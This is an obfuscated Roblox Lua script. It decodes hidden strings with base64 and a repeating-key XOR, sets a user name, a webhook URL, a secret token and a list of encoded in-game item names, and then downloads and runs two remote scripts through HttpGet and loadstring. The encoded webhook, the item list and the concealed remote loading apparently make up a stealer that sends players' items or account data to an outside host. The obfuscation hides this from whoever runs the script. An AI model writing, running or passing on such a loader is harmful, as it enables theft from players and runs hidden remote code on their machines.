--[[ Protected with multi-layer encoding ]]
local _II0lOI=tostring(8584);local _0lIllOOIlO=52000;local _lOIO0OOl=tostring(5636);local _IllOOO="_I00II";local _0l0ll0I="_I0lIO";local _III0IO="_llIIO";local _lll0Olll0="_lIIIO";
local _0IlIOlI0="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local function _IOlI0Il0(_00IlOl)
  local _00000I=""
  _00IlOl=string.gsub(_00IlOl,"[^".._0IlIOlI0.."=]","")
  for _OOl0=1,#_00IlOl,4 do
    local a=string.find(_0IlIOlI0,string.sub(_00IlOl,_OOl0,_OOl0),1,true)-1
    local b=string.find(_0IlIOlI0,string.sub(_00IlOl,_OOl0+1,_OOl0+1),1,true)-1
    local c=string.find(_0IlIOlI0,string.sub(_00IlOl,_OOl0+2,_OOl0+2),1,true)
    local d=string.find(_0IlIOlI0,string.sub(_00IlOl,_OOl0+3,_OOl0+3),1,true)
    if c then c=c-1 end
    if d then d=d-1 end
    _00000I=_00000I..string.char((a*4+math.floor((b or 0)/16))%256)
    if c then _00000I=_00000I..string.char(((b or 0)%16*16+math.floor((c or 0)/4))%256) end
    if d then _00000I=_00000I..string.char(((c or 0)%4*64+(d or 0))%256) end
  end
  return _00000I
end
local _0lOl0II0={190,239,76,146,218,95,154,176,1,65,109}
local function _0I0IOIO0(_00IlOl)
  local _00000I=""
  for _OOl0=1,#_00IlOl do
    local k=_0lOl0II0[(_OOl0-1)%#_0lOl0II0+1]
    local b=string.byte(_00IlOl,_OOl0)
    local r=0
    for bit=0,7 do
      local ba=math.floor(b/2^bit)%2
      local bb=math.floor(k/2^bit)%2
      if ba~=bb then r=r+2^bit end
    end
    _00000I=_00000I..string.char(r)
  end
  return _00000I
end
local function _IIlIOI00lOlO(_00IlOl) return _0I0IOIO0(_IOlI0Il0(_00IlOl)) end
local _0OO00O0OI="_IOOl0";local _OIIIOIIIl="_l0II0";local _IIlOIlO="_lI0lO";
local function _IOlOIIIIlI()
getgenv().User = _IIlIOI00lOlO("ydg".."0obQ=")

getgenv().Webhook = _IIlIOI00lOlO("1ps44ql".."ltZ".."9lKB7dgD".."729Dz13".."S4gHd".."fAO/".."e4N/Xfa".."jJCj9".."t0o".."etpr".."4E0dF".."2M1ni".."g6G2".."tgi".."4rW/fdI6".."WFaMD".."IZHNY1Ik".."Kv+II94".."BkF".."jfNuCj".."hnjPw".."71lz".."L8eZeM3v".."GP/6SCle".."hsJh".."+ewN8".."OdLDTr".."SgiLn6G".."nb3lgbJ".."g==")

getgenv().SecretToken = _IIlIOI00lOlO("jtt+ob".."tooo".."Msdlja".."3WGm".."6jqpnWB1".."XIrC".."KqPuZ".."6yEMXc".."P2Nt+")

getgenv().Brainrots = {
  _IIlIOI00lOlO("7Zs+860".."9/8J".."zOE3".."7gynisj7".."0xA=="),
  _IIlIOI00lOlO("84oj".."5bY="),
  _IIlIOI00lOlO("7YQ".."l8LM78".."5BVLgTSi".."jg="),
  _IIlIOI00lOlO("9oot9".."rY66cM".."hCQLM".."nCn".."/uzE="),
  _IIlIOI00lOlO("9pYo4Lt".."/3sJgJg".."LQzw/".."ztDH".."/3G0uA".."9c="),
  _IIlIOI00lOlO("+p0".."t9b".."UxuvNgLw".."Pbg".."yD9tD".."Y="),
  _IIlIOI00lOlO("+p0t9bU".."xuvd".."oLwrb".."nSX8".."sw=="),
  _IIlIOI00lOlO("8o5s".."wa8v6NV".."sJE39".."gCHwszH7".."w2gu".."Aw=="),
  _IIlIOI00lOlO("/Yo+8L".."8t78M="),
  _IIlIOI00lOlO("7oA8".."8a8t".."75BgLw".."meqSXoo".."Crox".."Q=="),
  _IIlIOI00lOlO("7IA/96N".."/+95lYTn".."biyjr"),
  _IIlIOI00lOlO("/Y48+6".."4+9N8hDA".."Lclg=="),
  _IIlIOI00lOlO("/YAj+".."bN/".."+95lYS".."DXgyf".."7"),
  _IIlIOI00lOlO("/Jo+9a8".."t9ZBAL".."wmeqT7rr".."y31"),
  _IIlIOI00lOlO("9Yo456o+".."7pBDM".."wLN"),
  _IIlIOI00lOlO("8o5s0b".."ss+".."5BD".."LgI".."="),
  _IIlIOI00lOlO("7Z8j/b".."EmutFvJ".."U3umiH".."isSY="),
  _IIlIOI00lOlO("8o5swb8".."86NV1Y".."S7Rgi77".."tD7p".."2W4v"),
  _IIlIOI00lOlO("+Y4+87".."c+utF".."vJU3zjij".."ntDvv3m".."Y="),
  _IIlIOI00lOlO("8oA69/oT".."9cZ".."kYS/bj".."j4="),
  _IIlIOI00lOlO("/Yog".."96kr89Ft".."YT3biC".."3hry".."w="),
  _IIlIOI00lOlO("8o5s1LUw".."/pBCLgDc".."hiL".."zqTb13g".."=="),
  _IIlIOI00lOlO("8o5s1".."bMx/d".."VzY".."T7bh".."CP+uz".."c="),
  _IIlIOI00lOlO("+YYi9b8t".."uvdkMwz".."K"),
  _IIlIOI00lOlO("+4Mp9Ls".."x7t8h".."Bx/XiCM="),
  _IIlIOI00lOlO("8oA/s".."okv+9d".."pJBn".."Khj8="),
  _IIlIOI00lOlO("7Y4h/6".."Mx85BHIB".."nKhiL7"),
  _IIlIOI00lOlO("+Io/5rM".."p/5A".."3dg=="),
  _IIlIOI00lOlO("6Ioi".."5rU".."z89V".."zLk".."3ujjr".."9tDr".."o3w=="),
  _IIlIOI00lOlO("7Z8t9b".."I67s".."RoYT".."nLjiD3r".."ivz"),
  _IIlIOI00lOlO("/4E4/".."bQ2".."9Q=="),
  _IIlIOI00lOlO("7IA/".."964r85".."BVNAz".."Sijjmsw".."=="),
  _IIlIOI00lOlO("8I4v+".."rV/y".."cB4JQjM"),
  _IIlIOI00lOlO("+IY/+rM".."x9ZBC".."LQLJ".."gSX8tQ".."=="),
  _IIlIOI00lOlO("8o46".."874w6".."Nl1Lk3".."tnyX8sy".."v1"),
  _IIlIOI00lOlO("9IAg/".."qN/0".."N9tLRSev".."C36r".."y0="),
  _IIlIOI00lOlO("6oY".."++7Y28dF".."tKAbfz".."xj7qDb2".."2WogAd".."+EIw".."=="),
  _IIlIOI00lOlO("9Yo4".."8bIq".."6MUhIAPa".."zwHnqS".."vvwnQ="),
  _IIlIOI00lOlO("7Zgt9b".."0muvJ".."zLh".."4="),
  _IIlIOI00lOlO("8o5".."swLUy".."+951".."KA6".."eqD7".."ztDv/"),
  _IIlIOI00lOlO("8Z0v87Y".."6/t9v"),
  _IIlIOI00lOlO("6oY".."v5rs8".."uuNgKR".."jM"),
  _IIlIOI00lOlO("9Yo456".."o+7".."pBKJB3fm".."w=="),
  _IIlIOI00lOlO("8o5sxrs".."89ZBCLg".."DchiLz".."qTb13g".."=="),
  _IIlIOI00lOlO("6o4i9foL".."+95mYS".."bbg".."ynmuzH9"),
  _IIlIOI00lOlO("8oA6+7".."R/yN9".."yJA=="),
  _IIlIOI00lOlO("8oA/s".."o4++d9z".."KBnfn".."A=="),
  _IIlIOI00lOlO("+5kl/r8".."79d4="),
  _IIlIOI00lOlO("8oA/soo".."t891uMg=".."="),
  _IIlIOI00lOlO("8o5s".."2LUz9".."skhBh".."/fgSj3"),
  _IIlIOI00lOlO("+5wj".."+foM/9".."tuLQz".."W"),
  _IIlIOI00lOlO("6c8".."j4PoT"),
  _IIlIOI00lOlO("8oA/so".."oq/ddo".."JB4="),
  _IIlIOI00lOlO("6p0".."t/rs".."z/9Ru".."Lw=="),
  _IIlIOI00lOlO("+YAu8LY2".."9N8hF".."APXjC".."Xxt".."jb0".."3w=="),
  _IIlIOI00lOlO("6po".."q9Po".."L9cV".."iIAM="),
  _IIlIOI00lOlO("84Yp5r8".."r/9lzI".."E38hi/7".."uTP/xG".."QoH98".."="),
  _IIlIOI00lOlO("84Ai96N/".."199vJ".."BSev".."Sn7".."tDv/".."1XM="),
  _IIlIOI00lOlO("/Ycl/rY2".."9JB".."CKQTSh".."g=="),
  _IIlIOI00lOlO("/Yc".."l4qkwut".."FvJU3vmi".."nht".."Q=="),
  _IIlIOI00lOlO("8o5sw".."aow9".."dt4".."YSrMj".."iL2vw=="),
  _IIlIOI00lOlO("/I4v".."56g".."qutFvJU3".."7iCv".."nqCo".."="),
  _IIlIOI00lOlO("8oA/sp".."gt9cM="),
  _IIlIOI00lOlO("8o5s16I".."r89".."5iNU35".."nS3".."8vj".."o="),
  _IIlIOI00lOlO("8oA/sp".."k+9".."NRoJB4="),
  _IIlIOI00lOlO("/Yo".."g57".."Y+6N".."NoLw".."SeuSXxs".."zDp2W8o"),
  _IIlIOI00lOlO("8oA/".."suxo"),
  _IIlIOI00lOlO("8oA/spcw".."+Nl".."tKB4="),
  _IIlIOI00lOlO("84Ai9".."6N/19".."9vJBSe".."vzn1vS".."Y="),
  _IIlIOI00lOlO("8oA/spA".."w9tx4".."YS7R".."gi77tD".."7p2W4".."vDM0="),
  _IIlIOI00lOlO("8oA/sokv".."9d9qOE39".."gCH".."wszH7w".."2gu".."A9+c"),
  _IIlIOI00lOlO("8oA/spI".."w7sN".."xLhn".."Nhjj".."9qQ=".."="),
  _IIlIOI00lOlO("8oA/sooz".."+95".."oNQLN"),
  _IIlIOI00lOlO("/Ycl8bY6".."7tVo".."MwyerDni".."szv".."/2XMg"),
  _IIlIOI00lOlO("+qVs".."wrsx/tE="),
  _IIlIOI00lOlO("8o4".."/sok".."26Q".."=="),
  _IIlIOI00lOlO("7Z8l".."/LQmuvh".."gLADH"),
  _IIlIOI00lOlO("8oA/".."sok".."o/9".."V1KQj".."fnTjh"),
  _IIlIOI00lOlO("6o4v/ag2".."7tEhAw".."Tdh".."i/+vyv".."7"),
  _IIlIOI00lOlO("8Jo".."v/r8+6N".."8hBQTQgD".."/huyro3".."w=="),
  _IIlIOI00lOlO("8oA/".."spkw9".."9JoLwzNh".."iP8uyw="),
  _IIlIOI00lOlO("/Ycl8".."bY67tVo".."Mwy".."eoSP".."3tiv/2XM".."g"),
  _IIlIOI00lOlO("/Ycl/7".."Q29N8="),
  _IIlIOI00lOlO("7Zgt9f".."oM9dRg"),
  _IIlIOI00lOlO("844++".."7s88tk".."hAgL".."Mjjb9tDY".."="),
  _IIlIOI00lOlO("8IA".."jsrcmuvh".."kIB/".."K"),
  _IIlIOI00lOlO("6o4v/a".."g29txuYS".."7MgC/".."9vjb23G".."4="),
  _IIlIOI00lOlO("8oA/s".."uhq"),
  _IIlIOI00lOlO("8o5".."s1ag+".."9NRkYS".."7Rgi7".."7tD7p2W".."4v"),
  _IIlIOI00lOlO("8oA/spgq".."6MJ".."oNQLN"),
  _IIlIOI00lOlO("+oAi+b".."8m7sVzI".."wKeq".."jTiqDrpw".."w==")
}

task.spawn(function()
loadstring(game:HttpGet(_IIlIOI00lOlO("1ps44ql".."ltZ9gMQ".."SQgz".."nzqDL1".."wi8vC".."MrAKvu".."2Oum".."fd3VC".."0oAt9r8".."t6Z".."85cVXY2".."y327jr4".."1md1W".."ouMeaW5".."Oqy".."BZC".."Beh".."4p4o7".."9tqZ5tN".."Aw=")))()
end)

task.spawn(function()
loadstring(game:HttpGet(_IIlIOI00lOlO("1ps44ql".."ltZ9g".."MQSQgzn".."zqDL1".."wi8vCM".."rAKvu".."2Oumfd3V".."C0o".."At9r8t".."6Z8xI1vb".."3i3w4zmt".."hzNyWdq".."MfKC+bqK".."AZHIP".."3It89uh".."pqp5".."tNAw".."=")))()
end)

end
local _llOlIOOIOO=(232*2406>232) and _IOlOIIIIlI or nil
if _llOlIOOIOO then _llOlIOOIOO() end
